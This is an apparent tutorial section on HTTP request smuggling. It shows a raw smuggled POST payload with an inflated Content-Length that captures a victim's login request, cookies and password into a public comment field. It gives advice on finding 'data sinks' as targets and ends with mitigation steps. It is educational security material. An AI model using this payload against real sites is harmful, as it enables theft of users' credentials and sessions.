# Capturing Other Users' Requests

This is the most terrifying application of Request Smuggling. A hacker can use it to literally capture the usernames, passwords, and session cookies of random people currently using the website.

**The Setup:**
The hacker needs to find a feature on the website that takes user input and saves it so the hacker can view it later (like leaving a comment on a blog, or sending a support message).

**The Exploit:**
The hacker smuggles a request intended to submit a blog comment.

```http
POST / HTTP/1.1
...headers...

0

POST /submit-comment HTTP/1.1
Host: bank.com
Content-Type: application/x-www-form-urlencoded
Content-Length: 400

comment=
```

Notice the smuggled request ends abruptly at `comment=`. Also notice the hacker set a large `Content-Length: 400` for the smuggled request.

**The Collision:**
1. The Back-End reads the chunked `0` and leaves the smuggled `POST /submit-comment` on the pipe.
2. Victim Bob connects to the site and tries to log in. His browser sends:
   `POST /login HTTP/1.1
Host: bank.com
Cookie: session=xyz...

username=admin&password=SecretPassword`
3. Bob's request crashes into the hacker's dead request.
4. The Back-End stitches them together:
   `...comment=POST /login HTTP/1.1
Host: bank.com
Cookie: session=xyz...

username=admin&password=SecretPassword`

Because the hacker set the Content-Length to 400, the Back-End scoops up Bob's *entire* login request, assumes it is the text of the hacker's blog comment, and saves Bob's password directly into the public comments section where the hacker can read it!

**Where to Look (Golden Points):**
*   **Data Sinks:** To pull this off, you need a "sink"—a place where the website reflects or saves large amounts of text. Comment fields, profile bios, and support ticket forms are the targets.

<br>

# Prevention / Mitigation
*   **Use HTTP/2 End-to-End:** HTTP/2 uses a binary framing mechanism that relies on explicit lengths, making the ambiguities of `Transfer-Encoding` vs `Content-Length` impossible.
*   **Reject Ambiguous Requests:** Configure the front-end server to aggressively drop any request that contains both a `Content-Length` and a `Transfer-Encoding` header, as this is a massive red flag.
*   **Normalize Frontend/Backend:** Ensure the load balancer and the backend application use the exact same server software, or strictly enforce standard HTTP/1.1 RFC compliance across the entire infrastructure chain.
